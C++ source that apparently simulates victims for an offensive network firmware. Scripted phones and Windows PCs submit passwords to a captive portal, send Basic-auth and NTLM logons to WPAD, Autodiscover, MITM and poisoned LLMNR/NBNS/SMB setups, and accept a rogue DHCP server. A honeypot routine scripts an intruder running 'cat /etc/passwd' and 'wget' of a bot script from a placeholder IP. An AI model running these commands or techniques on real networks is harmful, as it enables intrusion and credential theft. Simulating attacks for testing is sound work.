// Fictional people and computers that fall for the access points and servers the firmware runs.
#include "net.h"
#include "ntlm.h"
#include "rt.h"
#include <WiFi.h>
#include <WiFiUdp.h>
#include <deque>
#include <map>
typedef const std::string S;
extern std::string simModuleName;
static bool has(S& s, const char* x) { return s.find(x) != std::string::npos; }
static std::string between(S& s, S& a, S& b) { size_t p = s.find(a); if (p == std::string::npos) return ""; p += a.size(); return s.substr(p, s.find(b, p) - p); }
static void say(S& t) { simEvent("victim", t.c_str()); }
struct Person { const char *device, *mail, *pass, *user; }; static const Person kPeople[] = {{"iPhone", "julie.martin@example.com", "Sunshine2024!", "j.martin"}, {"Galaxy S23", "sam.durand@example.org", "motdepasse123", "s.durand"}, {"Pixel 8", "ana.lopez@example.net", "Barcelona_10", "a.lopez"}, {"ThinkPad", "leo.b@corp.example", "Welcome1", "leo.b"}};

// ---- a tiny HTTP client: sends one request, hands over the raw answer ----
static void fetch(uint16_t port, IPAddress from, S& req, std::function<void(S&, ConnP)> then = nullptr) {
  auto c = simDial(port, from); if (!c) return; std::weak_ptr<SimConn> w = c; auto fired = std::make_shared<bool>(false);
  auto fin = [then, fired, w] { if (*fired) return; auto c = w.lock(); if (!c) return; *fired = true; if (then) then(c->in, c); };
  c->onData = [fin](SimConn& c) { size_t e = c.in.find("\r\n\r\n"); if (e == std::string::npos) return; size_t p = c.in.find("Content-Length: "); if (p != std::string::npos && p < e && c.in.size() >= e + 4 + atoi(c.in.c_str() + p + 16)) fin(); }; c->onClose = [fin](SimConn&) { fin(); };
  static std::deque<ConnP> keep; keep.push_back(c); if (keep.size() > 24) keep.pop_front(); c->send(req, 3);
}
static std::string get(S& path, S& host, S& extra = "") { return "GET " + path + " HTTP/1.1\r\nHost: " + host + "\r\nUser-Agent: Mozilla/5.0 (simulated)\r\n" + extra + "\r\n"; }
static std::string post(S& path, S& host, S& type, S& body, S& extra = "") { return "POST " + path + " HTTP/1.1\r\nHost: " + host + "\r\nContent-Type: " + type + "\r\nContent-Length: " + std::to_string(body.size()) + "\r\n" + extra + "\r\n" + body; }
static std::string enc(S& s) { std::string o; char b[4]; for (uint8_t c : s) if (isalnum(c) || c == '.' || c == '-' || c == '_') o += c; else { snprintf(b, sizeof b, "%%%02X", c); o += b; } return o; }
static std::string dnsQuery(S& host, int type = 1) { std::string q = le(esp_random(), 2) + std::string("\1\0\0\1\0\0\0\0\0\0", 10); size_t i = 0; while (i <= host.size()) { size_t e = host.find('.', i); if (e == std::string::npos) e = host.size(); q += (char)(e - i); q += host.substr(i, e - i); i = e + 1; } q += '\0'; q += '\0'; q += (char)type; return q + std::string("\0\1", 2); }
static std::string clientHello(S& host) {
  auto w16 = [](size_t v) { std::string s; s += (char)(v >> 8); s += (char)v; return s; }; std::string sni = w16(host.size() + 3) + '\0' + w16(host.size()) + host, ext = w16(0) + w16(sni.size()) + sni, b = std::string("\3\3") + std::string(32, 'R') + '\0' + w16(4) + std::string("\x13\1\x13\2", 4) + std::string("\1\0", 2) + w16(ext.size()) + ext, h = std::string("\1\0", 2) + w16(b.size()) + b; return std::string("\x16\3\1", 3) + w16(h.size()) + h;
}

// ---- Windows logging on over SMB2 or through an NTLM proxy ----
static std::string smb2(int cmd, uint64_t mid, uint64_t sid, S& body) { std::string p = std::string("\xFESMB", 4) + le(64, 2) + le(0, 2) + le(0, 4) + le(cmd, 2) + le(1, 2) + le(0, 4) + le(0, 4) + le(mid, 8) + le(0xFEFF, 4) + le(0, 4) + le(sid, 8) + std::string(16, '\0') + body, h; h += '\0'; h += (char)(p.size() >> 16); h += (char)(p.size() >> 8); h += (char)p.size(); return h + p; }
static std::string setup(S& sec) { return le(25, 2) + le(0x0100, 2) + le(1, 4) + le(0, 4) + le(88, 2) + le(sec.size(), 2) + le(0, 8) + sec; }
static void smbLogon(IPAddress from, S& user, S& dom, S& host, S& pass) {
  auto c = simDial(445, from); if (!c) return; static std::deque<ConnP> keep; keep.push_back(c); if (keep.size() > 8) keep.pop_front(); auto st = std::make_shared<int>(0);
  c->onData = [=](SimConn& c) { while (c.in.size() >= 4) { size_t n = (uint8_t)c.in[1] << 16 | (uint8_t)c.in[2] << 8 | (uint8_t)c.in[3]; if (c.in.size() < 4 + n) return; std::string p = c.in.substr(4, n); c.in.erase(0, 4 + n); uint64_t sid = rdLe(p, 40, 8);
    if (*st == 0) { *st = 1; c.send(smb2(1, 1, 0, setup(ntlmType1())), 15); } else if (*st == 1) { size_t k = p.find(std::string("NTLMSSP\0", 8)); if (k == std::string::npos) { c.fin(); return; } *st = 2; c.send(smb2(1, 2, sid, setup(ntlmType3(p.substr(k), user, dom, host, pass))), 15); say(host + ": Windows sends the login of " + dom + "\\" + user); } else { c.fin(20); return; } } };
  c->send(smb2(0, 0, 0, le(36, 2) + le(3, 2) + le(1, 2) + le(0, 2) + le(0, 4) + std::string(16, 'G') + le(0, 8) + le(0x0202, 2) + le(0x0210, 2) + le(0x0300, 2)), 8);
}
static void ntlmHttp(IPAddress from, S& req1, S& hdr, const std::function<std::string(S&)>& build, S& user, S& dom, S& host, S& pass) {
  fetch(80, from, req1, [=](S&, ConnP) { auto c = simDial(80, from); if (!c) return; static std::deque<ConnP> keep; keep.push_back(c); if (keep.size() > 8) keep.pop_front(); auto st = std::make_shared<int>(0);
    c->onData = [=](SimConn& c) { size_t e = c.in.find("\r\n\r\n"); if (e == std::string::npos || *st) return; std::string h = c.in.substr(0, e + 2), t = between(h, "Authenticate: NTLM ", "\r\n"); c.in.clear(); if (t.empty()) return; *st = 1; c.send(build(hdr + ": NTLM " + b64(ntlmType3(unb64(t), user, dom, host, pass)) + "\r\n"), 20); say(host + ": sends the login of " + dom + "\\" + user); };
    c->send(build(hdr + ": NTLM " + b64(ntlmType1()) + "\r\n"), 10); });
}

// ---- phones joining our access point ----
static uint32_t s_apAt = 0; static int s_step[4]; static std::string s_apFor; static uint32_t s_next[4];
static IPAddress staIp(int i) { IPAddress a = WiFi.softAPIP(); return IPAddress(a[0], a[1], a[2], i + 2); }
static void phone(int i, uint32_t now) {
  const Person& p = kPeople[i]; IPAddress ip = staIp(i); int st = s_step[i]++; std::string gw = WiFi.softAPIP().toString().c_str(), dev = p.device; bool dns = simUdpBound(53); if (!simListening(80) && !dns) { s_step[i] = st; s_next[i] = now + 500; return; } auto later = [&](uint32_t ms) { s_next[i] = now + ms; };
  if (st == 0) { if (dns) simUdpIn(53, ip, 50000 + i, dnsQuery("connectivitycheck.example")); later(400); return; }
  S& m = simModuleName;
  if (m == "WiFi Dead Drop") {
    if (st == 1) { fetch(80, ip, get("/", gw)); say(dev + " opens the dead drop page"); later(3500); } else if (st == 2) { static const char* notes[] = {"Meet at the usual place, 18:00", "Badge printer code changed", "Nice hack!", "Who left this here?"}; fetch(80, ip, post("/dd-note", gw, "application/x-www-form-urlencoded", std::string("msg=") + enc(notes[i]))); say(dev + " leaves a note"); later(5000); }
    else if (st == 3) { std::string b = "--simboundary\r\nContent-Disposition: form-data; name=\"data\"; filename=\"note-from-" + std::string(p.user) + ".txt\"\r\nContent-Type: text/plain\r\n\r\n" + std::string(3000 + i * 4000, 'x') + "\r\n--simboundary--\r\n"; fetch(80, ip, post("/dd-upload", gw, "multipart/form-data; boundary=simboundary", b)); say(dev + " uploads a file"); later(6000); } else if (st < 8) { fetch(80, ip, get("/dd-list", gw)); later(7000); } else later(60000); return; }
  if (m == "MITM Proxy") {
    static const char* hosts[] = {"news.example", "shop.example", "intranet.corp.example", "mail.example", "cdn.example", "api.weather.example"}; std::string h = hosts[esp_random() % 6]; if (dns) { simUdpIn(53, ip, 50000 + esp_random() % 9000, dnsQuery(h)); if (esp_random() & 1) simUdpIn(53, ip, 50000 + esp_random() % 9000, dnsQuery(h, 28)); }
    simAfter(500, [=] { int k = esp_random() % 4; if (k == 0) { auto c = simDial(443, ip); static std::deque<ConnP> keep; if (c) { keep.push_back(c); if (keep.size() > 8) keep.pop_front(); c->send(clientHello(h)); std::weak_ptr<SimConn> w = c; simAfter(1200, [w] { if (auto c = w.lock()) c->fin(); }); } } else if (k == 1) { fetch(80, ip, get("/account", h, "Authorization: Basic " + b64(std::string(p.user) + ":" + p.pass) + "\r\nConnection: close\r\n")); say(dev + " signs in on http://" + h); } else fetch(80, ip, get(k == 2 ? "/" : "/blog/", h, "Connection: close\r\n")); }); later(1800 + esp_random() % 2600); return; }
  if (m == "WPAD Abuse") {
    if (st == 1) { fetch(80, ip, get("/wpad.dat", "wpad")); say(dev + " asks for the proxy file wpad.dat"); later(2500); } else if (st % 4 == 2 && i >= 2) { std::string u = "GET http://intranet.corp.example/ HTTP/1.1\r\nHost: intranet.corp.example\r\nProxy-Connection: Keep-Alive\r\n"; ntlmHttp(ip, u + "\r\n", "Proxy-Authorization", [u](S& h) { return u + h + "\r\n"; }, p.user, "CORP", i == 3 ? "LAPTOP-LEO" : "PC-ANA", i == 3 ? "Welcome1" : "123456"); later(9000); } else later(6000); return; }
  if (m == "Autodiscover Abuse") {
    std::string xml = std::string("<?xml version=\"1.0\"?><Autodiscover><Request><EMailAddress>") + p.mail + "</EMailAddress></Request></Autodiscover>", host, path = "/autodiscover/autodiscover.xml"; host = std::string("autodiscover.") + (strchr(p.mail, '@') + 1);
    if (st == 1 && i < 2) { fetch(80, ip, post(path, host, "text/xml", xml, "Authorization: Basic " + b64(std::string(p.user) + ":" + p.pass) + "\r\n")); say(dev + " mail app looks for its server"); later(20000); } else if (st == 1) { ntlmHttp(ip, post(path, host, "text/xml", xml), "Authorization", [=](S& h) { return post(path, host, "text/xml", h.size() > 200 ? "" : xml, h); }, p.user, "CORP", i == 3 ? "LAPTOP-LEO" : "PC-ANA", "Welcome1"); later(20000); } else later(60000); return; }
  if (st == 1) { fetch(80, ip, get("/generate_204", "connectivitycheck.example")); later(700); } else if (st == 2) { fetch(80, ip, get("/", gw)); say(dev + " opens the portal page"); later(5000 + esp_random() % 4000); }
  else if (st == 3 && i != 2) { fetch(80, ip, post("/", gw, "application/x-www-form-urlencoded", "email=" + enc(p.mail) + "&password=" + enc(p.pass))); say(dev + " types a password in the portal"); later(9000); } else if (st < 8) { fetch(80, ip, get("/", gw)); later(12000); } else later(60000);
}
static void accessPoint(uint32_t now) {
  if (!simApUp()) { s_apAt = 0; return; } std::string id = simApSsid() + "|" + simModuleName; if (!s_apAt || (id != s_apFor && simModuleName.size())) { if (!s_apAt || simApSsid() + "|" != s_apFor.substr(0, simApSsid().size() + 1)) { s_apAt = now; for (int i = 0; i < 4; i++) s_next[i] = 0; } for (int i = 0; i < 4; i++) s_step[i] = 0; s_apFor = id; }
  int n = 0; for (int i = 0; i < 4; i++) { uint32_t join = s_apAt + 3000 + i * 6500; if (now < join) continue; n = i + 1; if (!s_next[i]) { s_next[i] = now + 900; say(std::string(kPeople[i].device) + " joins " + simApSsid()); } } simStations(n);
  for (int i = 0; i < n; i++) if (now >= s_next[i]) phone(i, now);
}

// ---- computers of the LAN calling out ----
struct Pc { int ip; const char *host, *dom, *user, *pass; }; static const Pc kPc[] = {{30, "DESKTOP-WIN11", "WORKGROUP", "user", "123456"}, {31, "LAPTOP-JM", "CORP", "j.martin", "Password1"}, {32, "PC-RECEPTION", "CORP", "reception", "azerty"}};
static IPAddress pcIp(int k) { bool usb = simModuleName == "Lockpicker"; return usb ? IPAddress(192, 168, 7, 2) : simStaUp() ? IPAddress(192, 168, 1, kPc[k].ip) : IPAddress(192, 168, 4, kPc[k].ip); }
static const char* kNames[] = {"FILESRV", "PRINTSRV", "WPAD", "INTRANET", "NAS-OLD"}; static uint32_t s_nameNext = 0; static int s_nameNo = 0; static std::map<uint16_t, int> s_asked;
static std::string nbnsQuery(std::string n) { n.resize(15, ' '); n += ' '; std::string e; for (uint8_t c : n) { e += (char)('A' + (c >> 4)); e += (char)('A' + (c & 15)); } return le(esp_random(), 2) + std::string("\1\x10\0\1\0\0\0\0\0\0\x20", 11) + e + std::string("\0\0\x20\0\1", 5); }
static std::string llmnrQuery(S& n) { std::string q = le(esp_random(), 2) + std::string("\0\0\0\1\0\0\0\0\0\0", 10); q += (char)n.size(); return q + n + std::string("\0\0\1\0\1", 5); }
static void nameLookups(uint32_t now) {
  if (!(simUdpBound(137) || simUdpBound(5355)) || !simListening(445) || now < s_nameNext) return; bool usb = simModuleName == "Lockpicker"; s_nameNext = now + 7000 + esp_random() % 4000; if (s_nameNo == 0) { s_nameNo = 1; s_nameNext = now + 2500; return; }
  int k = usb ? 1 : s_nameNo % 3; std::string n = kNames[s_nameNo % 5]; s_nameNo++; uint16_t port = 51000 + esp_random() % 9000; s_asked[port] = k; if (s_asked.size() > 40) s_asked.erase(s_asked.begin()); say(std::string(kPc[k].host) + ": who is " + n + "?"); if ((s_nameNo & 1) && simUdpBound(5355)) simUdpIn(5355, pcIp(k), port, llmnrQuery(n)); else simUdpIn(137, pcIp(k), port, nbnsQuery(n));
}
static uint32_t s_lpNext = 0;
static void lockpicker(uint32_t now) {   // the PC on the USB port honours the proxy it was given
  if (simModuleName != "Lockpicker" || !simListening(80)) { s_lpNext = 0; return; } if (!s_lpNext) { s_lpNext = now + 3000; return; } if (now < s_lpNext) return; s_lpNext = now + 14000; IPAddress ip(192, 168, 7, 2); auto& p = kPc[1]; fetch(80, ip, get("/wpad.dat", "192.168.7.1"));
  simAfter(900, [=] { std::string u = "GET http://www.msftconnecttest.com/connecttest.txt HTTP/1.1\r\nHost: www.msftconnecttest.com\r\nProxy-Connection: Keep-Alive\r\n"; ntlmHttp(ip, u + "\r\n", "Proxy-Authorization", [u](S& h) { return u + h + "\r\n"; }, p.user, p.dom, p.host, p.pass); });
}
static uint32_t s_ssdpNext = 0;
static void ssdpSearch(uint32_t now) {
  if (simModuleName != "SSDP Poisoner" || !simUdpBound(1900) || now < s_ssdpNext) return; s_ssdpNext = now + 3500 + esp_random() % 4000; int k = esp_random() % 3; static const char* st[] = {"ssdp:all", "upnp:rootdevice", "urn:schemas-upnp-org:device:MediaRenderer:1"}; simUdpIn(1900, pcIp(k), 52000 + k, std::string("M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: \"ssdp:discover\"\r\nMX: 2\r\nST: ") + st[esp_random() % 3] + "\r\n\r\n"); say(std::string(kPc[k].host) + " looks for network devices");
}
static uint32_t s_hpNext = 0; static int s_hpNo = 0;
static void honeypot(uint32_t now) {
  if (simModuleName != "HoneyPot" || !simListening(23)) { s_hpNext = 0; return; } if (!s_hpNext) { s_hpNext = now + 3500; return; } if (now < s_hpNext) return; s_hpNext = now + 45000;
  static const std::vector<std::string> who[] = {{"root", "xc3511", "uname -a", "cat /etc/passwd", "wget http://203.0.113.9/bot.sh", "chmod 777 bot.sh", "ps aux", "exit"}, {"pi", "raspberry", "whoami", "ls -la", "cat notes.txt", "ifconfig", "sudo su", "exit"}}; auto& w = who[s_hpNo++ % 2]; auto c = simDial(23, IPAddress(192, 168, 1, s_hpNo & 1 ? 66 : 50)); if (!c) return; say("Someone connects to the honeypot"); auto i = std::make_shared<size_t>(0);
  static ConnP keep; keep = c; c->onData = [i, &w](SimConn& c) { S& t = c.in; bool ask = (t.size() > 1 && (t.substr(t.size() - 2) == ": " || t.substr(t.size() - 2) == "$ " || t.substr(t.size() - 2) == "# ")); if (!ask) return; c.in.clear(); if (*i < w.size()) { c.send(w[(*i)++] + "\r\n", 1800); } else c.fin(200); };
}
// ---- DHCP clients meeting the rogue server ----
static uint32_t s_dhNext = 0; static int s_dhNo = 0; static const char* kDh[] = {"Galaxy-S23", "MacBook-Air", "Tablet", "Smart-Plug", "Laptop-HR", "Console"};
static std::string dhcp(int k, int type, S& opts) { std::string p = std::string("\1\1\6\0SIM", 7) + (char)k + std::string(20, '\0') + std::string("\x9A\x51\1\2\3", 5) + (char)(0x20 + k) + std::string(10 + 192, '\0') + std::string("\x63\x82\x53\x63\x35\1", 6) + (char)type + opts; std::string h = kDh[k % 6]; p += (char)12; p += (char)h.size(); p += h; p += (char)255; while (p.size() < 300) p += '\0'; return p; }
static void dhcpClients(uint32_t now) { bool on = simUdpBound(67) && (simModuleName.rfind("Rogue DHCP", 0) == 0 || simModuleName == "Network Hijacking"); if (!on) { s_dhNext = 0; s_dhNo = 0; return; } if (!s_dhNext) { s_dhNext = now + 2000; return; } if (now < s_dhNext) return; s_dhNext = now + 5000 + esp_random() % 3000; int k = s_dhNo++ % 11; say(std::string(kDh[k % 6]) + " asks for an address"); simUdpIn(67, IPAddress((uint32_t)0), 68, dhcp(k, 1, "")); }

// Datagrams from the firmware that are meant for a victim. Returns true when handled here.
bool simVictimUdp(NetworkUDP& s, IPAddress to, uint16_t port, S& d) {
  if (port == 68 && d.size() > 243) { int k = d[7], type = d[242]; if (d.compare(4, 3, "SIM")) return true; char ip[20]; snprintf(ip, sizeof ip, "%d.%d.%d.%d", (uint8_t)d[16], (uint8_t)d[17], (uint8_t)d[18], (uint8_t)d[19]); if (type == 2) { std::string o = std::string("\x32\4", 2) + d.substr(16, 4) + std::string("\x36\4", 2) + d.substr(20, 4); simAfter(300, [k, o] { simUdpIn(67, IPAddress((uint32_t)0), 68, dhcp(k, 3, o)); }); } else if (type == 5) say(std::string(kDh[k % 6]) + " accepts " + ip + ", gateway and DNS are now this device"); return true; }
  auto it = s_asked.find(port); if (it != s_asked.end() && s.localPort() != 1900) { int k = it->second; s_asked.erase(it); IPAddress ip = pcIp(k); simAfter(250, [k, ip] { auto& p = kPc[k]; smbLogon(ip, p.user, p.dom, p.host, p.pass); }); return true; }
  if (port >= 52000 && port < 52003 && has(d, "LOCATION: ")) { static uint32_t last = 0; uint32_t now = simNowUs() / 1000; if (now - last < 900) return true; last = now; std::string u = between(d, "LOCATION: ", "\r\n"); size_t k = u.find('/', 7); if (k != std::string::npos) { std::string path = u.substr(k); simAfter(400, [path, to] { fetch(80, to, get(path, "device"), [](S& r, ConnP) { std::string n = between(r, "<friendlyName>", "</friendlyName>"); if (n.size()) say("A computer now lists the fake device \"" + n + "\""); }); }); } return true; }
  return port >= 50000 && to[2] != 1;
}
void simVictims() { uint32_t now = simNowUs() / 1000; accessPoint(now); nameLookups(now); lockpicker(now); ssdpSearch(now); honeypot(now); dhcpClients(now); if (!simListening(445)) s_nameNo = 0; }
